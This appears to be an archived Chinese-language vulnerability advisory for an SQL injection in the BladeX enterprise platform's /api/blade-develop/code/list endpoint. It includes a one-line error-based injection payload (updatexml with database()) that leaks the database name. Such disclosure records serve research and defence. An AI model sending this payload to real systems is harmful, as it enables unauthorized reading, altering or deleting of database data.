---
title: BladeX企业级开发平台 /api/blade-develop/code/list SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: BladeX企业级开发平台
published: '2024-11-08'
poc: Public
language: http
source: https://gobysec.net/updates#BladeX
biupoc_url: https://poc.biu.life/ti/MGZMEzT8tPXodYE-62xSJMU4_pcGmDAIeJQ5dQ8mzFkqJi1Y_s4FJ-pk5_vKXIldxME2EbMUs3xDRMRxv784QVaKJNmKdbGV17uHbUEjWJSb87BLe4zGflDpUrkjmxiroWo
references: []
---

# BladeX企业级开发平台 /api/blade-develop/code/list SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MGZMEzT8tPXodYE-62xSJMU4_pcGmDAIeJQ5dQ8mzFkqJi1Y_s4FJ-pk5_vKXIldxME2EbMUs3xDRMRxv784QVaKJNmKdbGV17uHbUEjWJSb87BLe4zGflDpUrkjmxiroWo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：BladeX企业级开发平台
- **收录日期**：2024-11-08
- **PoC 状态**：Public

## 描述

BladeX企业级开发平台的 /api/blade-develop/code/list 接口存在SQL注入漏洞，攻击者可以通过该漏洞执行恶意的SQL语句，进而获取、修改或删除数据库中的数据。

## PoC

```http
/api/blade-develop/code/list?updatexml(1,concat(0x7e,database(),0x7e),1)=1
```

独立文件：[`pocs/2024/2024_bladex企业级开发平台-api-blade-develop-code-list-sql-注入漏洞.http`](../../pocs/2024/2024_bladex企业级开发平台-api-blade-develop-code-list-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#BladeX
- 无
